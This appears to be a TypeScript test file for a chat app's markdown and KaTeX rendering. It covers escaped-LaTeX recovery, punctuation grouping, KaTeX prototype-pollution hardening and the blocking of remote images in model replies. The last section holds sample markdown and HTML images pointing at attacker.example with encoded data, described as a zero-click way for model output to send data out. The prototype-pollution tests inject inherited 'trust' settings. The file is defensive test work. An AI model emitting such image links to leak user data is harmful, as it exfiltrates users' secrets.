import React from "react";
import assert from "node:assert/strict";
import { it, describe } from "node:test";
import { renderToStaticMarkup } from "react-dom/server";
import { parseHTML } from "linkedom";
import { HostMarkdown } from "../components/host-markdown.tsx";
import { ToolContentResponse, MessageResponse } from "../components/ai-elements/message.tsx";
import { readFileSync } from "node:fs";
import katex from "katex";
import { Reasoning, ReasoningContent } from "../components/ai-elements/reasoning.tsx";

(globalThis as Record<string, unknown>).React = React;

// Exact learner-facing strings from the reported determinant question. Recovery
// is display-only: neither persisted source nor option/answer identities change.
const determinant = String.raw`Expand the determinant $\\det\\begin{pmatrix} 1-\\lambda & 2 \\\\ 3 & 4-\\lambda \\end{pmatrix}$ and simplify.`;
const options = [String.raw`$\lambda^2 - 5\lambda + 4$`, String.raw`$\lambda^2 + 5\lambda + 2$`,
  String.raw`$\lambda^2 - 5\lambda + 14$`, String.raw`$\lambda^2 - 5\lambda - 2$`];
function render(text: string, host = true) {
  return parseHTML(`<html><body>${renderToStaticMarkup(host ? <HostMarkdown text={text} />
    : <ToolContentResponse mode="static" controls={false} isAnimating={false} linkSafety={{ enabled: false }}>{text}</ToolContentResponse>)}</body></html>`).document;
}
const annotations = (doc: Document) => [...doc.querySelectorAll(".katex[data-tex]")].map(node => node.getAttribute("data-tex"));
function displayOnly(doc: Document) {
  assert.equal(doc.querySelector("button,details,summary,input,[role='button'],[data-plugin-renderer]"), null);
}
it("plugin Markdown matches native question presentation for the exact overescaped determinant and all four normally escaped options", () => {
  const source = [determinant, ...options].join("\n\n");
  const host = render(source), native = render(source, false);
  assert.equal(native.querySelectorAll(".katex").length, 5);
  assert.equal(host.querySelectorAll(".katex").length, 5);
  assert.equal(host.querySelector(".katex-error"), null);
  assert.deepEqual(annotations(host), annotations(native));
  assert.equal(annotations(host)[0], String.raw`\det\begin{pmatrix} 1-\lambda & 2 \\ 3 & 4-\lambda \end{pmatrix}`);
  displayOnly(host);
});
it("valid matrix rows, inline/display math and literal code retain the existing shared Markdown behavior", () => {
  const valid = String.raw`Compute the determinant $\det\begin{pmatrix} 3 & 1 \\ 2 & 4 \end{pmatrix}$.

$x^2$ and \(y^2\).

$$
\begin{pmatrix} 1 & 2 \\ 3 & 4 \end{pmatrix}
$$`;
  const literal = String.raw`$\\det\\begin{pmatrix} 1 & 2 \\\\ 3 & 4 \\end{pmatrix}$`;
  const host = render(valid + "\n\n`" + literal + "`\n\n```text\n" + literal + "\n```"), native = render(valid, false);
  assert.equal(host.querySelectorAll(".katex").length, 4); assert.equal(host.querySelector(".katex-error"), null);
  assert.deepEqual(annotations(host), annotations(native));
  assert.equal(host.querySelector("[data-streamdown='inline-code']")?.textContent, literal);
  assert.ok(host.querySelector("[data-streamdown='code-block-body']")?.textContent?.includes(literal));
  displayOnly(host);
});

/**
 * Punctuation glue (components/md-nobreak.ts): inline code/math and the
 * punctuation touching them render inside one span.lh-nobreak, which the
 * session page moves as one unit. Static render through MessageResponse.
 */



function groups(md: string) {
	const html = renderToStaticMarkup(<MessageResponse mode="static">{md}</MessageResponse>);
	const { document } = parseHTML(`<div id="r">${html}</div>`);
	const root = document.getElementById("r")!;
	return {
		root,
		glued: [...root.querySelectorAll(".lh-nobreak")].map((g) => ({
			text: g.textContent,
			math: g.querySelectorAll(".katex").length,
			code: g.querySelectorAll("code").length,
		})),
	};
}

describe("punctuation glue", () => {
	it("glues trailing punctuation to inline math (rendered by KaTeX inside the group)", () => {
		const { glued, root } = groups("for a function $f$, the slope.");
		assert.equal(glued.length, 1);
		assert.equal(glued[0]!.math, 1);
		assert.ok(glued[0]!.text!.endsWith(","));
		assert.ok(root.textContent!.includes(" the slope."), "the rest of the sentence stays outside");
	});

	it("glues leading and trailing punctuation to inline code", () => {
		const { glued } = groups("call it (`foo()`). Next");
		assert.deepEqual(glued, [{ text: "(foo())." , math: 0, code: 1 }]);
	});

	it("joins spans separated only by punctuation into one group", () => {
		const { glued } = groups("pairs $a$,$b$; done");
		assert.equal(glued.length, 1);
		assert.equal(glued[0]!.math, 2);
		assert.ok(glued[0]!.text!.endsWith(";"));
	});

	it("leaves spans with no touching punctuation, letters and code blocks alone", () => {
		assert.equal(groups("a $x$ b and `y` c").glued.length, 0);
		assert.equal(groups("中文`代码`中文").glued.length, 0, "letters (CJK) never glue: the text keeps wrapping");
		assert.equal(groups("```js\nf(x),\n```").glued.length, 0);
		assert.equal(groups("$$\nx,\n$$").glued.length, 0, "display math is not inline");
	});

	it("a link holding only code glues WHOLE: no text moves into or out of the link", () => {
		const { glued, root } = groups("see [`foo()`](https://example.com/x), then");
		assert.equal(glued.length, 1);
		const group = root.querySelector(".lh-nobreak")!;
		// (Streamdown renders links as its link-safety button.)
		const link = group.querySelector('[data-streamdown="link"]')!;
		assert.ok(link, "the link itself is inside the group");
		assert.equal(link.textContent, "foo()", "the link's text is exactly its code");
		assert.ok(group.textContent!.endsWith(","), "the comma rides beside the link, outside it");
		// A link with more than the span is not a unit: nothing is pulled in.
		const mixed = groups("see [the `foo()` call](https://example.com/x), then").root;
		assert.equal(mixed.querySelector('[data-streamdown="link"]')!.textContent, "the foo() call");
		assert.equal(mixed.querySelector('.lh-nobreak [data-streamdown="link"]'), null);
	});

	it("only a single KaTeX base, or its sole-formula punctuation group, is eligible for the session fallback", () => {
		const css = readFileSync(new URL("../app/globals.css", import.meta.url), "utf8");
		const selector = css.match(/\/\* Amos, 2026-12-11: a single KaTeX base[^]*?\*\/\s*([^{}]+)\{\s*overflow-x: auto;/)?.[1]?.trim();
		assert.ok(selector);
		const matched = (md: string, preview = false) => {
			const { root } = groups(md);
			root.setAttribute("data-session-surface", "");
			if (preview) root.firstElementChild!.setAttribute("data-question-preview", "");
			return [...root.querySelectorAll(selector)].map((el) => el.className);
		};
		assert.deepEqual(matched("Use $x$ here"), ["katex"]);
		assert.deepEqual(matched("Use ($x$), here"), ["lh-nobreak"]);
		assert.deepEqual(matched("Use (**$x$**), here"), ["lh-nobreak"]);
		assert.deepEqual(matched("Use $x + y = z$ here"), []);
		assert.deepEqual(matched("Use ($x + y = z$), here"), []);
		assert.deepEqual(matched("Use $x$,$y$ here"), []);
		assert.deepEqual(matched("Use $x$,`y` here"), []);
		assert.deepEqual(matched("$$\nx\n$$"), []);
		assert.deepEqual(matched("Use $x$ here", true), []);
	});

	it("CJK punctuation glues like Latin", () => {
		const { glued } = groups("用`map`，然后");
		assert.equal(glued.length, 1);
		assert.ok(glued[0]!.text!.endsWith("，"));
	});
});

/** GHSA-238p-pmpm-9mq7: inherited properties must not become KaTeX authority.
 * Output is inspected as inert strings/LinkeDOM; no resource or script is run.
 * node:test runs files in separate processes. Within this file all prototype
 * mutations are synchronous, non-concurrent, and restored even on failure.
 */


const blocked = String.raw`\href{https://katex-security.invalid/blocked}{blocked}`;
function withoutAuthority(html: string) {
	const { document } = parseHTML(html);
	assert.equal(document.querySelectorAll("[href], [src], a, img, script, iframe").length, 0, "inherited authority must not emit active HTML or URL attributes");
	assert.ok(html.includes("blocked"), "the formula was actually processed");
}
function withPrototype(key: string, value: unknown, run: () => void) {
	const previous = Object.getOwnPropertyDescriptor(Object.prototype, key);
	try {
		Object.defineProperty(Object.prototype, key, { value, configurable: true, writable: true });
		run();
	} finally {
		if (previous) Object.defineProperty(Object.prototype, key, previous);
		else Reflect.deleteProperty(Object.prototype, key);
	}
}
function markdown() {
	return renderToStaticMarkup(React.createElement(MessageResponse, { mode: "static" }, `$${blocked}$`));
}

describe("KaTeX prototype read-side security", { concurrency: false }, () => {
	it("ignores Object.prototype.trust in direct and app markdown rendering", () => {
		withPrototype("trust", true, () => {
			withoutAuthority(katex.renderToString(blocked, { strict: false }));
			withoutAuthority(markdown());
		});
	});
	it("ignores trust inherited from a custom options prototype", () => {
		const options = Object.assign(Object.create({ trust: true }), { strict: false });
		withoutAuthority(katex.renderToString(blocked, options));
	});
	it("ignores inherited schema defaults in direct and app markdown rendering", () => {
		withPrototype("default", true, () => {
			withoutAuthority(katex.renderToString(blocked, { strict: false }));
			withoutAuthority(markdown());
		});
	});
	it("ignores inherited schema processors, including for own trust:false", () => {
		withPrototype("processor", (value: unknown) => value === false ? true : value, () => {
			withoutAuthority(katex.renderToString(blocked, { strict: false, trust: false }));
			withoutAuthority(markdown());
		});
	});
	it("keeps own trust:false and own restricted callbacks restrictive", () => {
		withPrototype("trust", true, () => {
			withoutAuthority(katex.renderToString(blocked, { strict: false, trust: false }));
			const commands: string[] = [];
			withoutAuthority(katex.renderToString(blocked, {
				strict: false,
				trust: (context) => { commands.push(context.command); return context.command === "\\url"; },
			}));
			assert.deepEqual(commands, ["\\href"]);
		});
	});
	it("ignores inherited builtin namespace entries", () => {
		withPrototype("\\securityInherited", "INHERITED", () => {
			// The parser may reject it as an unknown function rather than an
			// undefined command; either way the inherited macro must not expand.
			assert.throws(() => katex.renderToString(String.raw`\securityInherited`), /KaTeX parse error/);
		});
	});
	it("does not restore an inherited macro as an own definition after a group", () => {
		const macros = Object.create({ "\\securityRestore": "INHERITED" });
		const html = katex.renderToString(String.raw`{\def\securityRestore{L}\securityRestore}`, { macros });
		assert.ok(parseHTML(html).document.querySelector(".katex-html")?.textContent?.includes("L"));
		assert.equal(Object.hasOwn(macros, "\\securityRestore"), false, "group restoration must delete, not promote an inherited value");
		assert.throws(() => katex.renderToString(String.raw`\securityRestore`, { macros }), /Undefined control sequence/);
	});
});

/**
 * Chat replies and the reasoning panel render model output. A remote image
 * there loads as soon as it renders, so ![x](https://host/?d=...) would send
 * data out with no click. Both renderers block remote images. (data: images
 * were already blocked by Streamdown's sanitize step; the app's image and
 * SVG cards don't render through markdown.)
 *
 * Classic JSX transform under tsx: React must be a global (see
 * render-markdown.test.tsx).
 */



const renderers = {
	host: (md: string) => renderToStaticMarkup(<HostMarkdown text={md} />),
	message: (md: string) => renderToStaticMarkup(<MessageResponse mode="static">{md}</MessageResponse>),
	reasoning: (md: string) => renderToStaticMarkup(<Reasoning open><ReasoningContent>{md}</ReasoningContent></Reasoning>),
};

const pixel = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

for (const [name, render] of Object.entries(renderers)) {
	describe(`${name}: remote images`, () => {
		it("a markdown image to another host renders a blocked badge, never an <img>", () => {
			const html = render("Here is the chart: ![chart](https://attacker.example/c.png?d=c2VjcmV0)");
			assert.doesNotMatch(html, /<img/);
			assert.doesNotMatch(html, /attacker\.example/);
			assert.match(html, /\[Image blocked: chart\]/);
		});

		it("raw HTML <img> and plain-http images are blocked the same way", () => {
			for (const md of ['<img src="https://attacker.example/p.png?d=x" alt="p">', "![p](http://attacker.example/p.png)", "![p](//attacker.example/p.png)"]) {
				const html = render(md);
				assert.doesNotMatch(html, /<img/, md);
				assert.doesNotMatch(html, /attacker\.example/, md);
			}
		});

		it("nothing preloads a remote image either", () => {
			assert.doesNotMatch(render("![chart](https://attacker.example/c.png)"), /rel="preload"/);
		});

		it("data: images stay as before: blocked by the sanitize step", () => {
			const html = render(`![dot](${pixel})`);
			assert.doesNotMatch(html, /<img/);
			assert.match(html, /\[Image blocked: dot\]/);
		});

		it("links retain each renderer's existing behavior", () => {
			const html = render("[the paper](https://example.com/paper)");
			assert.match(html, name === "host" ? /<a[^>]+href="https:\/\/example.com\/paper"[^>]*>the paper<\/a>/ : /<button[^>]+data-streamdown="link"[^>]*>the paper<\/button>/);
		});
	});
}
